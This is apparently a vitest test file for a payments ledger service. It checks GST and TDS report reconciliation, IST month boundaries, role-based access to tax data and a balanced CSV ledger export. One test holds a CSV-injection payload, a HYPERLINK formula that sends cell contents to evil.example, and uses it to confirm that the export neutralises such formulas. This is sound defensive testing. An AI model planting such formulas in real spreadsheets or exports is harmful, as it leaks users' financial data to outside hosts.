// Tax return inputs and the ledger export (docs/design/invoices-and-tax.md §4, I5) over a
// generated month of releases: reports agree with the postings and the books still balance.
import { sql } from 'drizzle-orm';
import { afterAll, beforeAll, beforeEach, describe, expect, it } from 'vitest';
import { csvCell, istMonth, tdsQuarter } from '../src/invoices/reports';
import { activePayee, fundedHold, releaseHold, VENDOR, VENDOR_9_5 } from './fixtures';
import { startHarness, type Harness } from './harness';

let h: Harness;

beforeAll(async () => {
  h = await startHarness();
});
afterAll(async () => {
  await h?.close();
});
beforeEach(async () => {
  await h.reset();
});

const pct = (paise: bigint, bps: bigint) => {
  const v = paise * bps;
  return v / 10_000n + (v % 10_000n >= 5_000n ? 1n : 0n);
};

/** A registered release the way Pricing builds it: 18% GST, 10% commission, TDS and TCS. */
function registered(taxable: bigint, interstate: boolean) {
  const gst = pct(taxable, 1800n);
  const tcs = pct(taxable, 50n);
  const commission = pct(taxable, 1000n);
  const cgst = tcs / 2n + (tcs % 2n);
  return {
    hold: taxable + gst,
    body: {
      payeeRef: VENDOR,
      payeeKind: 'vendor' as const,
      gstClassification: 'registered' as const,
      supplyPaise: String(taxable + gst),
      supplyTaxablePaise: String(taxable),
      commissionPaise: String(commission),
      commissionGstPaise: String(pct(commission, 1800n)),
      tdsPaise: String(pct(taxable, 10n)),
      ...(interstate
        ? { tcsIgstPaise: String(tcs), payeeStateCode: '27' }
        : { tcsCgstPaise: String(cgst), tcsSgstPaise: String(tcs - cgst) }),
    },
  };
}

function unregistered(value: bigint) {
  const gst95 = pct(value, 1800n);
  const commission = pct(value, 1000n);
  return {
    hold: value + gst95,
    body: {
      payeeRef: VENDOR_9_5,
      payeeKind: 'vendor' as const,
      gstClassification: 'unregistered' as const,
      supplyPaise: String(value),
      gst95Paise: String(gst95),
      commissionPaise: String(commission),
      commissionGstPaise: String(pct(commission, 1800n)),
      tdsPaise: String(pct(value, 10n)),
    },
  };
}

async function release(r: { hold: bigint; body: Parameters<typeof releaseHold>[3] }) {
  const { hold } = await fundedHold(h, r.hold);
  const res = await releaseHold(h, 'svc-projects', hold.id, r.body);
  expect(res.response.status, JSON.stringify(res.error)).toBe(200);
}

/** A month of releases on varied days: intra- and inter-state, registered and 9(5). */
async function generateOctober() {
  await activePayee(h);
  await activePayee(h, VENDOR_9_5, 'unregistered');
  const amounts = [1_234_567n, 9_999_999n, 450_001n, 77_777n, 12_000_000n, 3_333_333n];
  for (const [day, taxable] of amounts.entries()) {
    h.clock.set(new Date(Date.UTC(2026, 9, 2 + day * 4, 6)));
    await release(registered(taxable, day % 2 === 1));
    await release(unregistered(taxable / 3n + 1n));
  }
}

describe('GSTR-8 and 194-O inputs', () => {
  it('reconcile with the postings over a generated month, and the books balance', async () => {
    await generateOctober();
    const gstr8 = (
      await h.client('finance-1').GET('/v1/tax/gstr8', { params: { query: { month: '2026-10' } } })
    ).data;
    expect(gstr8?.reconciled).toBe(true);
    expect(gstr8?.suppliers).toHaveLength(1);
    expect(gstr8?.suppliers[0]).toMatchObject({ gstin: '29ABCDE1234F1Z5', partyRef: VENDOR });
    expect(gstr8?.suppliers[0]?.taxable.amountPaise).toBe(
      String(
        [1_234_567n, 9_999_999n, 450_001n, 77_777n, 12_000_000n, 3_333_333n].reduce(
          (a, b) => a + b,
          0n,
        ),
      ),
    );
    expect(gstr8?.reportedTcs.amountPaise).toBe(gstr8?.postedTcs.amountPaise);

    const tds = (
      await h
        .client('finance-1')
        .GET('/v1/tax/tds-194o', { params: { query: { fy: '2026-27', quarter: 3 } } })
    ).data;
    expect(tds?.reconciled).toBe(true);
    expect(tds?.payees.map((p) => p.partyRef).sort()).toEqual([VENDOR, VENDOR_9_5].sort());
    expect(tds?.payees.map((p) => p.pan)).toEqual(['ABCDE1234F', 'ABCDE1234F']);

    const [balance] = (
      await h.service.db.execute<{ total: string }>(
        sql`select coalesce(sum(amount_paise), 0)::text as total from postings`,
      )
    ).rows;
    expect(balance?.total).toBe('0');
  });

  it('puts a release at 23:59 IST on the 31st in October and one a minute later in November', async () => {
    await activePayee(h);
    h.clock.set(new Date('2026-10-31T18:29:00.000Z'));
    await release(registered(1_000_000n, false));
    h.clock.set(new Date('2026-10-31T18:31:00.000Z'));
    await release(registered(2_000_000n, false));
    const month = async (m: string) =>
      (await h.client('finance-1').GET('/v1/tax/gstr8', { params: { query: { month: m } } })).data
        ?.suppliers[0]?.taxable.amountPaise;
    expect(await month('2026-10')).toBe('1000000');
    expect(await month('2026-11')).toBe('2000000');
  });

  it('works out IST months and TDS quarters, and refuses bad periods', () => {
    expect(istMonth('2026-10')).toEqual({
      from: new Date('2026-09-30T18:30:00.000Z'),
      to: new Date('2026-10-31T18:30:00.000Z'),
    });
    expect(tdsQuarter('2026-27', 4)).toEqual({
      from: new Date('2026-12-31T18:30:00.000Z'),
      to: new Date('2027-03-31T18:30:00.000Z'),
    });
    expect(() => istMonth('2026-13')).toThrow(/YYYY-MM/);
    expect(() => tdsQuarter('2026-28', 1)).toThrow(/financial year/);
  });
});

describe('who reads tax figures (SVC-13)', () => {
  it('gives the returns, with full PANs, to Finance staff only, and services the summary', async () => {
    await activePayee(h);
    await release(registered(1_000_000n, false));
    const reports = (token: string) =>
      Promise.all([
        h
          .client(token)
          .GET('/v1/tax/tds-194o', { params: { query: { fy: '2026-27', quarter: 3 } } }),
        h.client(token).GET('/v1/tax/gstr8', { params: { query: { month: '2026-10' } } }),
      ]);
    // core-api's client and any other service, even one holding Finance's permission.
    for (const token of ['svc-core-api', 'svc-projects', 'svc-tax-reader', 'support']) {
      const [tds, gstr8] = await reports(token);
      expect([tds.response.status, gstr8.response.status], token).toEqual([403, 403]);
    }
    const [tds, gstr8] = await reports('finance-1');
    expect(tds.data?.payees).toMatchObject([{ partyRef: VENDOR, pan: 'ABCDE1234F' }]);
    expect(gstr8.data?.suppliers).toMatchObject([{ partyRef: VENDOR, gstin: '29ABCDE1234F1Z5' }]);

    const summary = (token: string) =>
      h.client(token).GET('/v1/parties/{partyRef}/tax-summary', {
        params: { path: { partyRef: VENDOR }, query: {} },
      });
    for (const token of ['svc-core-api', 'svc-projects', 'finance-1']) {
      expect((await summary(token)).data?.gross.amountPaise, token).toBe('1180000');
    }
    expect((await summary('support')).response.status).toBe(403);
  });
});

describe('ledger export', () => {
  it('writes a balanced CSV of every posting, for finance only', async () => {
    await generateOctober();
    const res = await h.app.inject({
      method: 'GET',
      url: '/v1/ledger/export?from=2026-09-30T18:30:00.000Z&to=2026-10-31T18:30:00.000Z',
      headers: { authorization: 'Bearer finance-1' },
    });
    expect(res.statusCode).toBe(200);
    expect(res.headers['content-type']).toMatch(/^text\/csv/);
    const [header, ...lines] = res.body.trim().split('\n');
    expect(header).toBe(
      'entry_id,date_ist,account_code,account_name,debit,credit,party_ref,source,description',
    );
    const paise = (rupees: string) => (rupees ? BigInt(rupees.replace('.', '')) : 0n);
    let debit = 0n;
    let credit = 0n;
    for (const line of lines) {
      const cols = csvFields(line);
      debit += paise(cols[4] ?? '');
      credit += paise(cols[5] ?? '');
    }
    expect(lines.length).toBeGreaterThan(50);
    expect(debit).toBe(credit);

    // R1-42's verify: the export matches the ledger. Each account's net in the file equals its
    // balance's change over the period, read from the balances route the way Finance would.
    const net = new Map<string, bigint>();
    for (const line of lines) {
      const cols = csvFields(line);
      const code = cols[2]!;
      net.set(code, (net.get(code) ?? 0n) + paise(cols[4] ?? '') - paise(cols[5] ?? ''));
    }
    const accounts = new Map(
      (
        await h.app.inject({
          method: 'GET',
          url: '/v1/ledger/accounts',
          headers: { authorization: 'Bearer finance-1' },
        })
      )
        .json<{ accounts: { code: string; normalBalance: 'debit' | 'credit' }[] }>()
        .accounts.map((a) => [a.code, a.normalBalance]),
    );
    const debitBalance = async (account: string, asOf: string) => {
      const res = await h.app.inject({
        method: 'GET',
        url: `/v1/ledger/balances?account=${account}&asOf=${asOf}`,
        headers: { authorization: 'Bearer finance-1' },
      });
      const balance = BigInt(res.json<{ balance: { amountPaise: string } }>().balance.amountPaise);
      return accounts.get(account) === 'credit' ? -balance : balance;
    };
    expect(net.size).toBeGreaterThan(3);
    for (const [account, change] of net) {
      const before = await debitBalance(account, '2026-09-30T18:29:59.999Z');
      const after = await debitBalance(account, '2026-10-31T18:29:59.999Z');
      expect(after - before, account).toBe(change);
    }

    const denied = await h.app.inject({
      method: 'GET',
      url: '/v1/ledger/export?from=2026-09-30T18:30:00.000Z&to=2026-10-31T18:30:00.000Z',
      headers: { authorization: 'Bearer support' },
    });
    expect(denied.statusCode).toBe(403);
    const tooLong = await h.app.inject({
      method: 'GET',
      url: '/v1/ledger/export?from=2025-01-01T00:00:00.000Z&to=2026-10-31T18:30:00.000Z',
      headers: { authorization: 'Bearer finance-1' },
    });
    expect(tooLong.json()).toMatchObject({ error: { code: 'PERIOD_INVALID' } });
  });

  it('defuses a description a spreadsheet would run as a formula (CSV injection)', async () => {
    const formula = '=HYPERLINK("https://evil.example/?d="&A1,"Open")';
    const proposed = await h.client('finance-1').POST('/v1/ledger/manual-entries', {
      body: {
        kind: 'adjustment',
        description: formula,
        lines: [
          { account: 'pa_fees_expense', amountPaise: '100', role: 'debit' },
          { account: 'funds_at_pa', amountPaise: '-100', role: 'credit' },
        ],
      },
    });
    await h.client('finance-2').POST('/v1/ledger/manual-entries/{manualEntryId}/approve', {
      params: { path: { manualEntryId: proposed.data!.id } },
    });
    const res = await h.app.inject({
      method: 'GET',
      url: '/v1/ledger/export?from=2026-09-30T18:30:00.000Z&to=2026-10-31T18:30:00.000Z',
      headers: { authorization: 'Bearer finance-1' },
    });
    const [, ...lines] = res.body.trim().split('\n');
    expect(lines.map((line) => csvFields(line)[8])).toEqual([`'${formula}`, `'${formula}`]);
  });

  it('quotes CR and prefixes every formula trigger in a cell', () => {
    expect(['=1+1', '+1', '-1', '@SUM(A1)', '\tx', 'plain'].map(csvCell)).toEqual([
      "'=1+1",
      "'+1",
      "'-1",
      "'@SUM(A1)",
      "'\tx",
      'plain',
    ]);
    expect(csvCell('\rcmd')).toBe(`"'\rcmd"`);
    expect(csvCell('a\rb')).toBe('"a\rb"');
    expect(csvCell('say "hi", then')).toBe('"say ""hi"", then"');
  });
});

/** RFC 4180 fields: quoted fields may hold commas and doubled quotes. */
function csvFields(line: string): string[] {
  const fields: string[] = [];
  let field = '';
  let quoted = false;
  for (let i = 0; i < line.length; i += 1) {
    const c = line[i];
    if (quoted) {
      if (c === '"' && line[i + 1] === '"') {
        field += '"';
        i += 1;
      } else if (c === '"') quoted = false;
      else field += c;
    } else if (c === '"') quoted = true;
    else if (c === ',') {
      fields.push(field);
      field = '';
    } else field += c;
  }
  fields.push(field);
  return fields;
}
